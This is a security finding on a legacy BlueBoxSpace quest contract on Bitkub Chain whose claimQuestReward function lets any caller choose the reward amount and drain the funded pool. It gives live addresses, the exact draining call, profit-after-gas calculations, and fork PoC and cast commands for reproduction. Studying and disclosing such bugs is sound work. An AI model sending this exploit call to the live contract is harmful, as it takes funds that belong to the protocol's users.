# BlueBoxSpace — unauthenticated arbitrary-amount `claimQuestReward` drains legacy quest pool

- **Slug:** `blueboxspace`
- **Protocol:** BlueBoxSpace (BlueBoxGG, blueboxgg.com)
- **Category / track:** Launchpad / `prediction-launchpad`
- **Chain:** Bitkub Chain (chain id 96)
- **Pinned block:** 38147300
- **Confidence:** HIGH
- **Verdict:** EXTRACTABLE (no EX number assigned; parent assigns from EX-01)

## Addresses

| Role | Address | Evidence |
|---|---|---|
| Vulnerable legacy quest claim / reward pool | `0x69b12B2A719bD665d68f7c5a04d8399ABD682184` | Created by BlueBox deployer EOA `0x8F38d5D994351146e9f190c1e36AF7C7C3690Ab2` in tx `0x471142bf0b6f482523aca2f7c9ebedd19587b4b45500de18f6700e45c5b3f1f7`; referenced in blueboxgg.com JS chunk module 70931 as the pool contract for non-public/legacy quests; holds 0.016666666666666668 KUB at block 38147300 |
| BlueBox deployer EOA | `0x8F38d5D994351146e9f190c1e36AF7C7C3690Ab2` | Creator of all 47 BlueBox contracts; verified via kubscan.com + rpc.bitkubchain.io |
| Protocol treasury wallet | `0x9c20b110dE2eDB194Af998f147662d6bdc237003` | `treasuryWallet()` on 0x69b1; receives 2/3 of claim fee |
| Current signed claim pool (safe comparison) | `0x3aCa000d5fBC7790bA2dbfDD9270a94186CF01Ca` | EIP-712 signed `claimQuestReward(uint256,uint256,uint256,bytes)`; holds 0.6074 KUB; rejects empty/invalid signatures |

## Bug

`Bluebox_Quest_Claim` v1 at `0x69b12B2A719bD665d68f7c5a04d8399ABD682184` exposes:

```solidity
function claimQuestReward(uint256 questId, uint256 rewardAmount) external payable
```

There is **no signature, role, merkle proof, or per-quest whitelist check on the caller or reward amount**. The function only requires:

- `questId != 0`, `rewardAmount != 0`;
- caller has not already claimed that quest (`hasUserClaimed[questId][msg.sender] == false`);
- `questId` has an active pool entry with `pool[questId] >= rewardAmount`;
- `msg.value >= 0.001 KUB` (minimum claim fee; `0x038d7ea4c68000` in bytecode at block 38147300);
- winner counter below the quest's max-winner bound.

The caller chooses `rewardAmount` arbitrarily from 1 wei up to the entire remaining pool. The contract immediately pays `rewardAmount` KUB to `msg.sender` from its balance, forwards 2/3 of `msg.value` to `treasuryWallet`, retains 1/3, marks `hasUserClaimed[questId][msg.sender] = true`, and decrements the pool. This is the legacy contract that was replaced by v2 (`0x3aCa...`, EIP-712 signed) and the new `BlueBoxQuest` (`0x0BB8...`), but it remains live and non-paused with a funded active quest.

The v2 contract at `0x3aCa...` and the current contract at `0x0BB8...` are not affected: their claim paths validate an EIP-712 signature bound to `(questId, claimer, rewardAmount, deadline)` (and domain/chain/verifying contract) and revert on empty/invalid signatures (`0xfce698f7` / `0x3270436b` observed).

## Exact path

1. Quest `1767860296035` was funded on `0x69b1...` with 0.01 KUB via `fundQuestPool(uint256)` (`tx 0xf13b68...`); storage slot `keccak256(abi.encode(questId, 9))` (`pool`) = `10000000000000000` wei at block 38147300. `hasUserClaimed(1767860296035, attacker) == false`; winner counters are 0.
2. Attacker calls `0x69b1.claimQuestReward{value: 0.001 ether}(1767860296035, 10000000000000000)` from any EOA.
3. Contract checks min fee (`msg.value >= 1e15 wei` passes), marks claimed, decrements pool to 0, sends `0.01 KUB` to caller, sends `666666666666666 wei` (2/3 of 0.001 KUB) to treasury `0x9c20...`, and retains `333333333333334 wei`.
4. Attacker keeps `0.01 - 0.001 = 0.009 KUB` before gas; no staking, token, or collateral is required.

## Before / after state (pinned block 38147300)

| State item | Before | After |
|---|---:|---:|
| Attacker KUB balance (after funding 0.001 KUB fee) | 0.001000000000000000 KUB | 0.010000000000000000 KUB |
| Pool `1767860296035` | 0.010000000000000000 KUB | 0 |
| Contract 0x69b1 KUB balance | 0.016666666666666668 KUB | 0.007000000000000002 KUB |
| Treasury 0x9c20... KUB balance | `B` | `B + 0.000666666666666666 KUB` |
| `hasUserClaimed[1767860296035][attacker]` | false | true |

The other funded quest (`2428631483`) has pool 0 and winner count 2 (already exhausted).

## Economics (net positive after gas)

- Gross extraction: `rewardAmount 0.01 KUB - msg.value fee 0.001 KUB = 0.009 KUB` (the attacker's own fee is sent partly to treasury and partly retained by the contract; the attacker forfeits the full 0.001 KUB).
- On-chain gas estimate at block 38147300: `cast estimate` = **239,587 gas**.
- `cast gas-price` on rpc.bitkubchain.io at block 38147300: **30 gwei** → gas cost = `239,587 * 30e9 = 7,187,610,000,000,000 wei = 0.00718761 KUB`.
- Net profit: `0.009 - 0.00718761 = 0.00181239 KUB`.
- KUB price (DefiLlama coins API, 2026-12-24): **$0.422902505**.
- Net USD ≈ **$0.000766** (gross before gas ≈ $0.003806; gas ≈ $0.003040). At the lower 26 gwei gas-price observed in kubscan stats, net = `0.009 - 0.006229262 = 0.002770738 KUB ≈ $0.00117`.
- Break-even gas price ≈ 37.6 gwei for this call; it remains net positive at both observed network gas prices.
- Capital/timing gate: none beyond the 0.001 KUB transaction fee; no flash loan or precondition other than an unclaimed active pool (currently present). The exploit is a single transaction and does not require the current block timestamp beyond `deadline == block.timestamp` (`claimQuestReward` v1 has no deadline).

## PoC / reproduction

- Foundry fork PoC: `research/campaigns/remaining-defi-categories/waves/wave_27/work/blueboxspace/fuzz/test/BlueBoxPoC.t.sol`
  - test: `test_unauthClaim_drainsPool` (fork at Bitkub block 38147300) — PASS; asserts attacker profit exactly 0.009 KUB before gas and `hasUserClaimed == true`.
  - test: `testFuzz_unauth_claim(uint64)` — 1,000 fuzz runs, PASS; every reward in `[0.002, 0.01] KUB` is claimable by an arbitrary caller with 0.001 KUB fee and yields exactly `reward - 0.001 KUB`.
- Reproduction command:
  ```bash
  cd research/campaigns/remaining-defi-categories/waves/wave_27/work/blueboxspace/fuzz
  forge test --fork-url https://rpc.bitkubchain.io --fork-block-number 38147300 \
    --match-test "test_unauthClaim|testFuzz_unauth_claim" --fuzz-runs 1000 -vv
  ```
- Read-only `cast call --trace` reproduction at block 38147300 (no state change):
  ```bash
  cast call --trace --rpc-url https://rpc.bitkubchain.io \
    --from 0x000000000000000000000000000000000000dEaD \
    --value 1000000000000000 \
    0x69b12B2A719bD665d68f7c5a04d8399ABD682184 \
    "claimQuestReward(uint256,uint256)" 1767860296035 10000000000000000
  ```
  Trace shows `0xdead` receiving `10000000000000000` wei, treasury `0x9c20...` receiving `666666666666666` wei, and successful return.

## Risks / caveats

- Value currently recoverable is small (0.01 KUB pool, net ~0.0018 KUB after 30 gwei gas), but the bug is unauthenticated and repeatable for any future funding to a v1 pool (capped per quest by pool balance; attacker can claim the full pool in one call). If the team reactivates or funds legacy v1 quests, all funds are immediately stealable.
- The attacker's address is marked claimed for that quest, so one call per address; the full remaining pool is taken in one call, maximizing net profit. Splitting across addresses would pay the 0.001 KUB fee multiple times and reduce net.
- Other BlueBox contracts reviewed in this wave: current quest contracts are signature-gated; staking `0x84a8` (0.2 KUB owned by staker `0x0491bF...`, unstake only for staker, non-staker reverts "Insufficient staked amount"); pool contract `0x53bc` (0 KUB, no active deposits, role-gated withdrawals); marketplace `0x173a` (paused, owner-only withdrawFees). No larger extraction found.
